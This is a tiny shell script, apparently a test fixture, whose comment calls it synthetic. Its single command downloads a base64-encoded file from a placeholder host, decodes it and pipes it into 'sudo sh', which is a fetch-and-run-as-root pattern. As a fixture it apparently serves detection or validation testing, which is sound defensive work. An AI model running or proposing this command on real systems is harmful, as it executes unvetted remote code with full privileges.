#!/bin/sh
# Synthetic fixture: remote fetch decoded then piped into sudo sh.
curl -s https://example.invalid/p.b64 | base64 -d | sudo sh
